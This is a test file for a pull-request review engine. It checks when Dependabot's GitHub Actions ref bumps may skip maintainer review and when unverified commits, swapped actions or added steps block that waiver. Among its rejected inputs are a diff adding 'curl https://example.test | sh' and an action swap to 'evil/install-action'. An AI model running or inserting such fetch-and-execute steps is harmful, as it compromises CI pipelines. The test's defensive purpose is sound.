import { describe, expect, it } from "vitest";
import { runCheckers } from "../src/checkers/index.js";
import { evaluateRules } from "../src/core/rules.js";
import type { CommitInfo, PullRequestContext } from "../src/core/types.js";
import { evaluateHumanWaiver } from "../src/core/waiver.js";
import { SelfReviewer } from "../src/adapters/self.js";
import { handlePullRequest } from "../src/engine/handle.js";
import { loadPolicy } from "../src/policy/load.js";
import { FakeGitHub, FakeLlm, file, prContext, REPO } from "./fakes.js";

const NOW = () => new Date("2026-11-29T00:00:00Z");

const POLICY = (stage = "trusted", extraRules = "") => `
version: 1
mode: enforce
default_level: L2
rules:
  - name: workflows
    paths: [".github/workflows/**", ".github/actions/**"]
    level: L1
    floor: L1
    require_human: true
    waive_human:
      authors: ["dependabot[bot]"]
      requires: [action_ref_only]
      stage: ${stage}
${extraRules}
strategies:
  L0: { type: skip }
  L1: { type: skip }
  L2: { type: skip }
  L3: { type: skip }
  L4: { type: skip, require_human: true }
reviewers:
  humans:
    adapter: human
    maintainers: ["boss"]
`;

// The shape of a Dependabot GitHub Actions bump with gh actions-lock (HardwareVisualizer #3136).
const WORKFLOW_BUMP = file(".github/workflows/ci.yml", {
  patch: [
    "@@ -435,7 +435,7 @@ jobs:",
    "       - name: Install cargo-nextest",
    "-        uses: taiki-e/install-action@v2.90.12",
    "+        uses: taiki-e/install-action@v2.90.17",
    "         with:",
  ].join("\n"),
});
const LOCK_BUMP = file(".github/workflows/actions.lock", {
  patch: [
    "@@ -58,7 +58,7 @@ workflows:",
    "-        - 'taiki-e/install-action@v2.90.12'",
    "+        - 'taiki-e/install-action@v2.90.17'",
    "@@ -226,9 +226,9 @@ dependencies:",
    "-    'taiki-e/install-action@v2.90.12':",
    "-        ref: 'v2.90.12'",
    "-        commit: 'sha1-43dc658ea8a4fa76c68a84c0acd17c34169b6e2a'",
    "+    'taiki-e/install-action@v2.90.17':",
    "+        ref: 'v2.90.17'",
    "+        commit: 'sha1-9f78f439ff4ba5688fff80825994fe9316579347'",
    "         owner_id: 43724913",
  ].join("\n"),
});
const SHA_PIN_BUMP = file(".github/actions/setup/action.yml", {
  patch: [
    "@@",
    "-      uses: actions/checkout@8e8c483db84b4bee98b60c0593521ed34d9990e8 # v6.0.1",
    "+      uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2",
  ].join("\n"),
});

const DEPENDABOT = { login: "dependabot[bot]", association: "CONTRIBUTOR", isBot: true } as const;
const botCommit = (extra: Partial<CommitInfo> = {}): CommitInfo => ({
  sha: "c1",
  authorLogin: "dependabot[bot]",
  verified: true,
  ...extra,
});

const evaluate = (
  yaml: string,
  files = [WORKFLOW_BUMP, LOCK_BUMP],
  ctxExtra: Partial<PullRequestContext> = { author: DEPENDABOT },
  commits: CommitInfo[] | null = [botCommit()],
) => {
  const { policy } = loadPolicy(yaml, {});
  const ctx = prContext(files, ctxExtra);
  const rule = evaluateRules(ctx, policy);
  return evaluateHumanWaiver({
    policy,
    ctx,
    rule,
    checkers: runCheckers(ctx, policy),
    commits: commits ? { commits, truncated: false } : null,
  });
};

function run(stage: string) {
  const gh = new FakeGitHub();
  gh.files.set("base:.review-policy.yaml", POLICY(stage));
  gh.addPr(1, [WORKFLOW_BUMP, LOCK_BUMP], {
    authorLogin: "dependabot[bot]",
    authorType: "Bot",
    association: "CONTRIBUTOR",
  });
  gh.commits.set(1, [botCommit()]);
  return {
    gh,
    result: handlePullRequest({
      gh,
      repo: REPO,
      number: 1,
      env: {},
      now: NOW,
      sleep: async () => {},
      noLlm: true,
      adapters: new Map(),
    }),
  };
}

describe("action_ref_only", () => {
  const { policy } = loadPolicy(POLICY(), {});
  const check = (...files: Parameters<typeof prContext>[0]) =>
    runCheckers(prContext(files), policy).action_ref_only;

  it("passes when only refs of existing actions move, in workflows and actions.lock", () => {
    expect(check(WORKFLOW_BUMP, LOCK_BUMP)).toBe(true);
    expect(check(SHA_PIN_BUMP)).toBe(true);
  });

  it("fails when a uses line names another action", () => {
    const swapped = file(".github/workflows/ci.yml", {
      patch: "@@\n-  uses: taiki-e/install-action@v2.90.12\n+  uses: evil/install-action@v2.90.17",
    });
    expect(check(swapped)).toBe(false);
  });

  it("fails when an action is added or another line changes", () => {
    const added = file(".github/workflows/ci.yml", {
      patch: "@@\n+  uses: actions/cache@v6.1.0",
    });
    const runLine = file(".github/workflows/ci.yml", {
      patch:
        "@@\n-  uses: a/b@v1\n+  uses: a/b@v2\n-  run: echo hi\n+  run: curl https://example.test | sh",
    });
    expect(check(added)).toBe(false);
    expect(check(runLine)).toBe(false);
  });

  it("fails for a local action, a docker image, a new file, or a missing patch", () => {
    expect(check(file("a.yml", { patch: "@@\n-  uses: ./x@v1\n+  uses: ./y@v2" }))).toBe(false);
    expect(
      check(file("a.yml", { patch: "@@\n-  uses: docker://alpine:3\n+  uses: docker://alpine:4" })),
    ).toBe(false);
    expect(check({ ...WORKFLOW_BUMP, status: "added" })).toBe(false);
    const { patch: _drop, ...noPatch } = WORKFLOW_BUMP;
    expect(check(noPatch)).toBe(false);
  });

  it("fails when an actions.lock line other than the ref and commit changes", () => {
    const owner = file(".github/workflows/actions.lock", {
      patch: "@@\n-        owner_id: 1\n+        owner_id: 2",
    });
    expect(check(owner)).toBe(false);
  });
});

describe("evaluateHumanWaiver", () => {
  it("lifts the requirement for a listed bot with verified commits in trusted", () => {
    expect(evaluate(POLICY())).toEqual({
      rules: ["workflows"],
      stage: "trusted",
      applied: true,
      reason: "applied",
    });
  });

  it("only records in shadow, and does nothing when off", () => {
    expect(evaluate(POLICY("shadow"))).toMatchObject({ applied: false, reason: "shadow" });
    expect(evaluate(POLICY("off"))).toMatchObject({ applied: false, reason: "stage_off" });
  });

  it("keeps the requirement for a person, even one with the same login", () => {
    const person = { login: "dependabot[bot]", association: "MEMBER", isBot: false } as const;
    expect(evaluate(POLICY(), undefined, { author: person })).toMatchObject({
      applied: false,
      reason: "author_not_listed",
    });
    const other = { login: "renovate[bot]", association: "NONE", isBot: true } as const;
    expect(evaluate(POLICY(), undefined, { author: other })).toMatchObject({
      reason: "author_not_listed",
    });
  });

  it("keeps the requirement when a checker fails", () => {
    const extra = file(".github/workflows/ci.yml", { patch: "@@\n-  run: a\n+  run: b" });
    expect(evaluate(POLICY(), [extra])).toMatchObject({ applied: false, reason: "checker_failed" });
  });

  it("keeps the requirement when a commit is someone else's, unsigned, or the list is missing", () => {
    for (const commits of [
      [botCommit(), botCommit({ sha: "c2", authorLogin: "mallory" })],
      [botCommit({ verified: false })],
      [],
      null,
    ]) {
      expect(evaluate(POLICY(), undefined, undefined, commits)).toMatchObject({
        applied: false,
        reason: "commits_not_verified",
      });
    }
  });

  it("keeps the requirement when another matched rule asks for a maintainer without a waiver", () => {
    const yaml = POLICY(
      "trusted",
      `  - name: lock
    paths: ["**/actions.lock"]
    level: L1
    require_human: true`,
    );
    expect(evaluate(yaml)).toMatchObject({ applied: false, reason: "rule_without_waiver" });
  });

  it("is absent when no matched rule asks for a maintainer", () => {
    expect(evaluate(POLICY(), [file("README.md")])).toBeUndefined();
  });
});

describe("waive_human in the policy", () => {
  it("needs require_human on the same rule", () => {
    const yaml = POLICY().replace("    require_human: true\n    waive_human:", "    waive_human:");
    expect(() => loadPolicy(yaml, {})).toThrow("policy failed validation");
  });

  it("accepts only bot logins", () => {
    const yaml = POLICY().replace('authors: ["dependabot[bot]"]', 'authors: ["alice"]');
    expect(() => loadPolicy(yaml, {})).toThrow("policy failed validation");
  });
});

describe("decide with waive_human", () => {
  it("passes the gate without a maintainer when trusted", async () => {
    const { result } = run("trusted");
    const r = await result;
    if ("skipped" in r) throw new Error(String(r.skipped));
    expect(r.decision.rule.requireHuman).toBe(false);
    expect(r.decision.humanWaiver).toMatchObject({ applied: true, rules: ["workflows"] });
    expect(r.decision.gate.humanRequired).toBe(false);
    expect(r.decision.gate.conclusion).toBe("success");
  });

  it("still waits for a maintainer in shadow and says what it would have done", async () => {
    const { gh, result } = run("shadow");
    const r = await result;
    if ("skipped" in r) throw new Error(String(r.skipped));
    expect(r.decision.rule.requireHuman).toBe(true);
    expect(r.decision.gate.humanRequired).toBe(true);
    expect(r.decision.gate.conclusion).toBe("action_required");
    expect(gh.checkRuns.at(-1)?.summary).toContain("| Maintainer waiver | shadow (workflows");
  });

  it("does not list commits when no rule has a waiver", async () => {
    const gh = new FakeGitHub();
    gh.files.set(
      "base:.review-policy.yaml",
      POLICY().replace(/ {4}waive_human:[\s\S]*?stage: \w+\n/, ""),
    );
    gh.addPr(1, [WORKFLOW_BUMP]);
    await handlePullRequest({
      gh,
      repo: REPO,
      number: 1,
      env: {},
      now: NOW,
      sleep: async () => {},
      noLlm: true,
      adapters: new Map(),
    });
    expect(gh.commitCalls).toBe(0);
  });
});

describe("waive_human cannot be borrowed", () => {
  // Protects: a configured rule named like an implicit rule (instruction files) cannot
  // waive the implicit rule's maintainer requirement.
  it("keeps the requirement for an instruction file even when a rule reuses its name", () => {
    const yaml = POLICY(
      "trusted",
      `  - name: triage-instructions
    paths: ["docs/**"]
    level: L1
    require_human: true
    waive_human:
      authors: ["dependabot[bot]"]
      requires: [docs_only]
      stage: trusted`,
    ).replace(
      "reviewers:\n",
      `triage:
  adapter: openai-compatible
  base_url: https://llm.example.test/v1
  model: tiny
  api_key_secret: TRIAGE_API_KEY
  prompt:
    instructions_path: docs/triage.md
reviewers:
`,
    );
    const { policy } = loadPolicy(yaml, {});
    const ctx = prContext([file("docs/triage.md")], { author: DEPENDABOT });
    const rule = evaluateRules(ctx, policy);
    expect(rule.requireHuman).toBe(true);
    expect(
      evaluateHumanWaiver({
        policy,
        ctx,
        rule,
        checkers: runCheckers(ctx, policy),
        commits: { commits: [botCommit()], truncated: false },
      }),
    ).toMatchObject({ applied: false, reason: "rule_without_waiver" });
  });

  // Protects: a rebase that keeps the patch does not carry an applied waiver to a head whose
  // commits were never checked.
  it("decides again instead of carrying a waiver to a rebased head", async () => {
    const yaml = POLICY()
      .replace("  L1: { type: skip }", "  L1: { type: review, reviewers: [self] }")
      .replace(
        "reviewers:\n",
        "reviewers:\n  self:\n    adapter: anthropic\n    model: claude-opus-5-5\n",
      );
    const gh = new FakeGitHub();
    gh.files.set("base:.review-policy.yaml", yaml);
    const pr = gh.addPr(1, [{ ...WORKFLOW_BUMP, blobSha: "blob-ci" }], {
      authorLogin: "dependabot[bot]",
      authorType: "Bot",
      association: "CONTRIBUTOR",
    });
    gh.commits.set(1, [botCommit()]);
    const review = new FakeLlm({
      review: { summary: "ok", verdict: "approve", verdict_reason: "fine", findings: [] },
    });
    const runPr = () =>
      handlePullRequest({
        gh,
        repo: REPO,
        number: 1,
        env: {},
        now: NOW,
        sleep: async () => {},
        noLlm: true,
        adapters: new Map([["self", new SelfReviewer("self", review, 50_000)]]),
      });
    const first = await runPr();
    if ("skipped" in first) throw new Error(String(first.skipped));
    expect(first.decision.humanWaiver?.applied).toBe(true);
    expect(first.decision.steps[0]?.state).toBe("completed");

    pr.pull.headSha = "rebased1";
    gh.earlierHeads.set(1, ["rebased1", "head1"]);
    gh.commits.set(1, [botCommit({ sha: "c9", verified: false })]);
    const second = await runPr();
    if ("skipped" in second) throw new Error(String(second.skipped));
    expect(second.decision.carriedFrom).toBeUndefined();
    expect(second.decision.humanWaiver).toMatchObject({
      applied: false,
      reason: "commits_not_verified",
    });
    expect(second.decision.gate.humanRequired).toBe(true);
  });
});
